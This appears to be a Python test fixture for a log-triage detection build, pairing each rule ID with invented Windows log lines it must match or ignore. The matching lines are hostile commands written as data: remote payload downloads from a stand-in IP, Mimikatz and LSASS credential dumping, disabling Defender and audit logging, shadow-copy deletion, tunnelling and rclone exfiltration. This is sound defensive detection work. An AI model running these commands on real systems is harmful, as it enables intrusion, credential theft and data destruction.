r"""Proof for every string-match rule: lines it must catch, and lines it must leave alone.

`tools/to_logtriage_pack.py` emits a rule only when it is listed here, compiles,
matches every line in the first list and matches none in the second. A
`detection_hint` that looks like a regex but is not listed stops the build, so a
description written in words cannot slip out as a rule that never fires.

Registry rules match the key and value as Sysmon 13 logs them, and as `reg add`
or PowerShell would set them. Every line here is invented. No client data.
"""

RUN = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion"
LSA = r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa"
DEF = r"HKLM\SOFTWARE\Microsoft\Windows Defender"

EXAMPLES = {
    # execution
    "EVD-EXE-001": (["powershell.exe -nop -w hidden -enc " + "SQBFAFgA" * 8], [r"powershell.exe -File C:\Scripts\encode-video.ps1"]),
    "EVD-EXE-002": (["powershell -c IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.5/a')"], ["powershell Invoke-WebRequest https://example.com/status"]),
    "EVD-EXE-003": (["powershell.exe -w hidden -nop -ep bypass -File a.ps1"], [r"powershell.exe -ExecutionPolicy Bypass -File C:\Windows\CCM\inventory.ps1"]),
    "EVD-EXE-004": (["powershell.exe -version 2 -c whoami"], ["powershell.exe -NoProfile -File report.ps1"]),
    "EVD-EXE-005": (["[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"], ["Get-MpComputerStatus"]),
    "EVD-EXE-008": (["mshta.exe http://192.0.2.5/a.hta"], ["mshta.exe"]),
    "EVD-EXE-009": (["regsvr32.exe /s /n /u /i:http://192.0.2.5/a.sct scrobj.dll"], [r"regsvr32.exe /s C:\Windows\System32\msxml3.dll"]),
    "EVD-EXE-010": ([r"rundll32.exe C:\Users\a\AppData\Local\x.dll,Start", "rundll32.exe"], [r"rundll32.exe shell32.dll,Control_RunDLL desk.cpl"]),
    "EVD-EXE-011": ([r"certutil.exe -urlcache -split -f http://192.0.2.5/a.exe a.exe"], ["certutil.exe -store My"]),
    "EVD-EXE-012": ([r"bitsadmin /transfer job http://192.0.2.5/a.exe C:\a.exe"], ["bitsadmin /list"]),
    "EVD-EXE-013": ([r"curl.exe http://192.0.2.5/a.exe -o C:\Users\Public\a.exe"], ["curl.exe https://example.com/health"]),
    "EVD-EXE-014": (["msiexec.exe /q /i http://192.0.2.5/a.msi"], [r"msiexec.exe /i C:\ccmcache\7\app.msi /qn"]),
    "EVD-EXE-015": ([r"msbuild.exe C:\Users\a\AppData\Local\Temp\a.csproj"], [r"msbuild.exe D:\src\app\app.sln"]),
    "EVD-EXE-016": ([r"wscript.exe C:\Users\a\Downloads\invoice.js"], [r"cscript.exe C:\Windows\System32\slmgr.vbs /dlv"]),
    "EVD-EXE-017": ([r"C:\Users\Public\update.exe -s", r'"C:\PerfLogs\a.exe"', r"C:\ProgramData\svc.exe"],
                    [r"C:\Users\a\AppData\Local\Microsoft\OneDrive\OneDrive.exe /background", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
                     r"C:\Windows\explorer.exe", r"C:\ProgramData\regid.1991-06.com.microsoft\regid.1991-06.com.microsoft_Windows.swidtag"]),
    "EVD-EXE-022": (["wsl.exe -e bash /mnt/c/a.sh"], ["wsl.exe --status"]),
    "EVD-EXE-023": (["pcalua -a calc.exe", r"cmstp.exe /s C:\a.inf"], ["forfiles /p D:\\logs /d -30"]),
    # persistence
    "EVD-PER-003": ([r'schtasks.exe /create /tn upd /tr "powershell -w hidden -f C:\a.ps1" /sc onlogon', r'schtasks /create /tn x /tr C:\Users\a\AppData\Local\a.exe /sc daily',
                     "Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute powershell.exe)"],
                    [r'schtasks.exe /create /tn Backup /tr "C:\Program Files\Backup\run.exe" /sc daily', "schtasks.exe /query /tn powershell"]),
    "EVD-PER-006": ([r'sc.exe config spooler binPath= "C:\a.exe"', r'sc failure spooler command= "C:\a.exe" actions= run/0', r"HKLM\System\CurrentControlSet\Services\x\ImagePath C:\a.exe",
                     r"reg add HKLM\SYSTEM\CurrentControlSet\Services\x\Parameters /v ServiceDll /d C:\a.dll"],
                    ["sc.exe config wuauserv start= auto", r"reg query HKLM\SYSTEM\CurrentControlSet\Services\x /v ImagePath", "sc.exe query spooler",
                     r"HKLM\System\CurrentControlSet\Services\DevicesFlowUserSvc_1a2b3\ImagePath C:\windows\system32\svchost.exe -k DevicesFlow"]),
    "EVD-PER-010": ([RUN + r"\Image File Execution Options\sethc.exe\Debugger C:\Windows\System32\cmd.exe",
                     'reg add "' + RUN + r'\Image File Execution Options\utilman.exe" /v Debugger /d cmd.exe /f'],
                    [RUN + r"\Image File Execution Options\app.exe\GlobalFlag DWORD (0x00000200)", 'reg query "' + RUN + r'\Image File Execution Options\sethc.exe" /v Debugger']),
    "EVD-PER-011": ([RUN + r"\SilentProcessExit\notepad.exe\MonitorProcess C:\a.exe", 'reg add "' + RUN + r'\SilentProcessExit\lsass.exe" /v MonitorProcess /d a.exe'],
                    [RUN + r"\SilentProcessExit\app.exe\ReportingMode DWORD (0x00000002)"]),
    "EVD-PER-014": ([LSA + r"\Security Packages kerberos msv1_0 evilssp", 'reg add ' + LSA + r' /v "Notification Packages" /t REG_MULTI_SZ /d scecli\0evil'],
                    ["reg query " + LSA + r' /v "Security Packages"', LSA + r"\LimitBlankPasswordUse DWORD (0x00000001)"]),
    "EVD-PER-015": ([r"netsh.exe add helper C:\a.dll", r"HKLM\SOFTWARE\Microsoft\NetSh\a C:\a.dll"], ["netsh.exe interface show interface", r"reg query HKLM\SOFTWARE\Microsoft\NetSh"]),
    "EVD-PER-024": ([r"bitsadmin /SetNotifyCmdLine job C:\a.exe NULL"], ["bitsadmin /list /allusers"]),
    "EVD-PER-026": ([r"cmd /c echo ssh-ed25519 AAAA >> C:\ProgramData\ssh\administrators_authorized_keys", r"C:\Users\a\.ssh\authorized_keys"],
                    [r"cmd /c type C:\Users\a\.ssh\authorized_keys", r"icacls C:\ProgramData\ssh\administrators_authorized_keys /inheritance:r", r"ssh-keygen -f C:\Users\a\.ssh\id_ed25519"]),
    "EVD-PER-030": (["bcdedit.exe /set testsigning on", "bcdedit /set nointegritychecks on"], ["bcdedit.exe /enum", "bcdedit /set testsigning off"]),
    # privilege escalation
    "EVD-PRV-003": ([r"\\.\pipe\msagent_8f", r"cmd.exe /c echo abcdef > \\.\pipe\abcdef", r"\postex_ssh_1a2b"], [r"\\.\pipe\spoolss", r"\\.\pipe\mojo.1234.5678", "cmd.exe /c echo done > out.txt"]),
    "EVD-PRV-008": ([r"C:\Program.exe", r'"C:\Program.exe" Files\Vendor\svc.exe'], [r'"C:\Program Files\Vendor\svc.exe"', r"C:\Tools\Program.exe.config"]),
    "EVD-PRV-013": ([r"HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated DWORD (0x00000001)",
                     r"reg add HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1"],
                    [r"reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated", r"HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated DWORD (0x00000000)"]),
    "EVD-PRV-016": (["PrintSpoofer64.exe -i -c cmd", "powershell . .\\PowerUp.ps1; Invoke-AllChecks", "winPEASx64.exe"], ["powershell Start-Service spooler", "powerupdate.exe /check"]),
    # defence evasion
    "EVD-DEF-002": (["sc.exe stop Sysmon64", "net stop WinDefend", "taskkill /f /im CSFalconService.exe", "sc config WinDefend start= disabled"],
                    ["sc.exe stop spooler", "sc.exe query WinDefend", "sc config WinDefend start= auto", "taskkill /im notepad.exe"]),
    "EVD-DEF-003": (["Set-MpPreference -DisableRealtimeMonitoring $true"], ["Set-MpPreference -DisableRealtimeMonitoring $false"]),
    "EVD-DEF-004": ([r"Add-MpPreference -ExclusionPath C:\ ", DEF + r"\Exclusions\Paths\C:\Temp DWORD (0x00000000)"], ["Get-MpPreference", 'reg query "' + DEF + r'\Exclusions\Paths"']),
    "EVD-DEF-005": (['reg add "' + DEF + r'\Features" /v TamperProtection /t REG_DWORD /d 0', DEF + r"\Features\TamperProtection DWORD (0x00000004)",
                     r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SmartScreenEnabled Off", "Set-MpPreference -AttackSurfaceReductionRules_Ids x -AttackSurfaceReductionRules_Actions Disabled"],
                    [DEF + r"\Features\TamperProtection DWORD (0x00000005)", "Set-MpPreference -AttackSurfaceReductionRules_Ids x -AttackSurfaceReductionRules_Actions Enabled"]),
    "EVD-DEF-006": (["netsh advfirewall set allprofiles state off"], ["netsh advfirewall show allprofiles"]),
    "EVD-DEF-007": (['auditpol.exe /set /subcategory:"Logon" /success:disable', "auditpol /clear /y"], ["auditpol.exe /get /category:*", 'auditpol /set /subcategory:"Logon" /success:enable']),
    "EVD-DEF-008": ([r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging\EnableScriptBlockLogging DWORD (0x00000000)",
                     r"reg add HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging /v EnableModuleLogging /t REG_DWORD /d 0 /f"],
                    [r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging\EnableScriptBlockLogging DWORD (0x00000001)"]),
    "EVD-DEF-009": (["logman stop EventLog-Application -ets", r"HKLM\SYSTEM\CurrentControlSet\Control\WMI\Autologger\EventLog-Security\Start DWORD (0x00000000)"],
                    ["logman query -ets", r"HKLM\SYSTEM\CurrentControlSet\Control\WMI\Autologger\AutoLogger-Diagtrack-Listener\Start DWORD (0x00000000)",
                     r"HKLM\SYSTEM\CurrentControlSet\Control\WMI\Autologger\EventLog-Security\Start DWORD (0x00000001)"]),
    "EVD-DEF-012": (["(Get-Item a.exe).CreationTime = '01/01/2019'", r"timestomp C:\a.exe -f C:\Windows\explorer.exe"], ["Get-ChildItem | Where-Object { $_.LastWriteTime -gt $d }", "Get-Item a | Sort-Object CreationTime"]),
    "EVD-DEF-014": ([r"attrib.exe +h +s C:\a.exe"], ["attrib.exe -r C:\\a.txt"]),
    "EVD-DEF-015": ([r"C:\$Recycle.Bin\S-1-5-21\a.exe", r"rundll32 C:\PerfLogs\a.dll,Go", r"C:\Windows\Tasks\run.bat"], [r"C:\Windows\System32\Tasks\Microsoft\Windows\Defrag", r"C:\PerfLogs\System\Diagnostics\report.xml", r"C:\$Recycle.Bin\S-1-5-21\$RGP72VA.dll"]),
    "EVD-DEF-016": ([r"sdelete64.exe -accepteula C:\a.exe", "cipher.exe /w:C", r"cmd /c del /f /q C:\Windows\Temp\a.exe"], ["cipher.exe /c a.txt", r"cmd /c del /f /q C:\Windows\Temp\*.log"]),
    "EVD-DEF-017": (["fsutil usn deletejournal /d C:", r"cmd /c del C:\Windows\Prefetch\A.EXE-1234.pf"], ["fsutil usn queryjournal C:", r"cmd /c dir C:\Windows\Prefetch"]),
    "EVD-DEF-019": (["C:\\Users\\a\\Downloads\\invoice\u202efdp.exe", r"C:\Users\a\invoice.pdf          .exe"], [r"C:\Users\a\invoice.pdf", r"C:\Tools\pdf viewer.exe"]),
    "EVD-DEF-022": (["wmic computersystem get model,manufacturer", "if ((Get-WmiObject Win32_BIOS).SerialNumber -match 'VMware') { exit }"], ["Get-CimInstance Win32_BIOS | Select-Object SerialNumber", "wmic os get caption"]),
    "EVD-DEF-024": (["bcdedit /set {current} safeboot network", r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\a /ve /d Service"], ["bcdedit /enum", r"reg query HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot\Minimal\x"]),
    "EVD-DEF-027": (["wmic product where \"name like '%Sophos%'\" call uninstall /nointeractive", "Uninstall-WindowsFeature -Name Windows-Defender"],
                    ["msiexec.exe /x {11111111-2222-3333-4444-555555555555} /qn", "wmic product where name='7-Zip' call uninstall", r"C:\Program Files\App\unins000.exe /reset"]),
    "EVD-DEF-029": ([LSA + r"\RunAsPPL DWORD (0x00000000)", "reg add " + LSA + " /v LsaCfgFlags /t REG_DWORD /d 0 /f"], [LSA + r"\RunAsPPL DWORD (0x00000001)", LSA + r"\LsaCfgFlagsDefault DWORD (0x00000000)"]),
    "EVD-DEF-030": ([r"HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential DWORD (0x00000001)",
                     r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1"],
                    [r"HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential DWORD (0x00000000)"]),
    "EVD-DEF-032": (["Clear-EventLog -LogName Security -ComputerName FS01"], ["wevtutil.exe qe System /c:5"]),
    # credential access
    "EVD-CRD-002": ([r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\a.dmp full"], ["rundll32.exe shell32.dll,Control_RunDLL"]),
    "EVD-CRD-004": ([r"reg.exe save HKLM\SAM C:\a.hiv"], [r"reg.exe query HKLM\SOFTWARE\Microsoft"]),
    "EVD-CRD-005": (['ntdsutil "ac i ntds" "ifm" "create full C:\\a" q q', r"copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\a"], ["ntdsutil files info", r"esentutl /g C:\db\app.edb"]),
    "EVD-CRD-012": (["vaultcmd.exe /list", "cmdkey /list", "rundll32 keymgr.dll,KRShowKeyMgr"], ["cmdkey /add:fs01 /user:a"]),
    "EVD-CRD-016": ([r"findstr /si password *.xml *.txt /s"], ["findstr error app.log"]),
    "EVD-CRD-018": (["Rubeus.exe dump", "sekurlsa::tickets /export", r"C:\a\0-40e10000-krbtgt.kirbi"], ["klist.exe tickets"]),
    "EVD-CRD-019": (["m.exe privilege::debug sekurlsa::logonpasswords", "kerberos::golden /user:a /ptt", "misc::skeleton"], ["Get-Service kerberos", "privilege debugging guide.docx"]),
    "EVD-CRD-024": (["adfind -f (servicePrincipalName=*)", "Get-ADUser -Filter {AdminCount -eq 1}", "setspn.exe -T corp -Q */*"], ["setspn.exe -L svc-sql", "Get-ADUser -Identity a"]),
    # discovery
    "EVD-DIS-003": (["nltest.exe /domain_trusts", "Get-ADTrust -Filter *", "Get-NetDomainTrust"], ["nltest.exe /sc_query:corp"]),
    "EVD-DIS-004": (['net.exe group "Domain Admins" /domain', "net localgroup administrators"], ["net.exe user a /domain", "net.exe start"]),
    "EVD-DIS-009": ([r"wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName", "sc query WinDefend"], ["sc query spooler", "tasklist"]),
    "EVD-DIS-011": (["quser /server:FS01", "qwinsta /server:FS01", "Get-NetSession -ComputerName FS01"], ["quser", "query user"]),
    "EVD-DIS-012": (["azurehound.exe list -t corp", "Get-AzureADUser -All $true", "az ad user list"], ["az vm list", "Get-MgUser -UserId a@example.com"]),
    "EVD-DIS-013": ([r"cmd /c dir C:\Users /s /b *.docx", r"Get-ChildItem C:\Users -Recurse -Include *.pdf,*.xlsx"], [r"cmd /c dir C:\Reports\a.pdf", r"Get-ChildItem C:\Logs -Recurse -Include *.log"]),
    "EVD-DIS-014": (["net accounts /domain", "Get-ADDefaultDomainPasswordPolicy"], ["net accounts"]),
    "EVD-DIS-015": (['Get-ADComputer -Filter "Name -like \'*veeam*\'"', "net group \"ESXi Admins\" /domain"], ['"C:\\Program Files\\Veeam\\Backup\\Veeam.Backup.Manager.exe"', "Get-ADComputer FS01"]),
    "EVD-DIS-016": (["wmic qfe list", "Get-HotFix", "powershell . .\\Sherlock.ps1; Find-AllVulns"], ["wmic os get version", "drwatson.exe"]),
    # lateral movement
    "EVD-LAT-002": ([r"cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1700000000 2>&1"], [r"cmd.exe /c whoami > C:\a.txt"]),
    "EVD-LAT-005": ([r"schtasks /create /s FS01 /tn a /tr C:\a.exe /sc once /st 00:00", r"schtasks /s FS01 /create /tn a /tr a.exe"], ["schtasks /create /tn a /tr a.exe /sc daily", "schtasks /query /s FS01"]),
    "EVD-LAT-009": (["tscon.exe 2 /dest:rdp-tcp#5"], ["tscon.exe /?"]),
    "EVD-LAT-011": ([r"copy C:\a.exe \\FS01\C$\Windows\Temp\a.exe", r"Copy-Item a.dll -Destination \\FS01\ADMIN$\a.dll", r"xcopy.exe tool.ps1 \\FS01\c$\t"],
                    [r"copy C:\report.docx \\FS01\Shared\report.docx", r"robocopy.exe D:\data \\FS01\C$\data"]),
    "EVD-LAT-013": ([r"reg query \\FS01\HKLM\SOFTWARE"], [r"reg query HKLM\SOFTWARE"]),
    "EVD-LAT-014": ([r"sc.exe \\FS01 create a binPath= C:\a.exe"], [r"sc.exe \\FS01 query spooler", r"sc create a binPath= C:\a.exe"]),
    "EVD-LAT-017": (["netsh interface portproxy add v4tov4 listenport=8080 connectport=3389 connectaddress=192.0.2.9", "chisel client 192.0.2.5:80 R:socks", "plink.exe -R 3389:127.0.0.1:3389 a@192.0.2.5"],
                    ["netsh interface portproxy show all", "plink.exe -l admin1 fs01", "ssh a@192.0.2.5"]),
    # exfiltration
    "EVD-EXF-003": ([r"rclone.exe copy D:\Finance remote:x", r"C:\a\rclone.exe --config a.conf sync D:\ mega:x", "MEGAsync.exe", "winscp.com /command \"open ftp://a@192.0.2.5\""], ["rclone.exe version", "WinSCP.exe /update"]),
    "EVD-EXF-004": (["ftp.exe -s:C:\\a.txt 192.0.2.5", "pscp.exe a.zip a@192.0.2.5:/tmp", "Send-MailMessage -To a@example.com -Attachments a.zip"], ["ftp.exe", "Send-MailMessage -To a@example.com -Subject Alert"]),
    # impact
    "EVD-IMP-001": (["vssadmin.exe delete shadows /all /quiet", "wmic shadowcopy delete", "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }"], ["vssadmin.exe list shadows", "wmic shadowcopy list brief"]),
    "EVD-IMP-002": (["bcdedit /set {default} recoveryenabled no"], ["bcdedit /set {default} recoveryenabled yes"]),
    "EVD-IMP-008": (["cipher /w:D", "sdelete.exe -z C:"], ["cipher /e a.txt", r"sdelete.exe C:\a.txt"]),
    "EVD-IMP-011": (["xmrig.exe -o stratum+tcp://pool.example:3333"], ["python.exe train.py"]),
    # registry and filesystem
    "EVD-REG-018": (["reg add " + LSA + " /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f", LSA + r"\DisableRestrictedAdmin DWORD (0x00000000)"], [LSA + r"\DisableRestrictedAdmin DWORD (0x00000001)"]),
    "EVD-FS-005": ([r"C:\Users\a\Downloads\invoice.pdf.exe", r"wscript.exe C:\a\scan.jpg.js"], [r"C:\Users\a\invoice.pdf", r"C:\Tools\pdf.exe"]),
}

# Written in words on purpose: a single line of text cannot show these.
NOT_A_STRING_MATCH = {
    "EVD-REG-029": "needs the time the key was written and a second sign",
    "EVD-REG-038": "needs the hive owner and the account's role",
    "EVD-FS-010": "a list of Prefetch file names; as a command-line rule it would mark administrators' tools red",
    "EVD-FS-013": "needs the list of files a Prefetch entry loaded",
    "EVD-FS-026": "a sequence of renames on one file record",
}
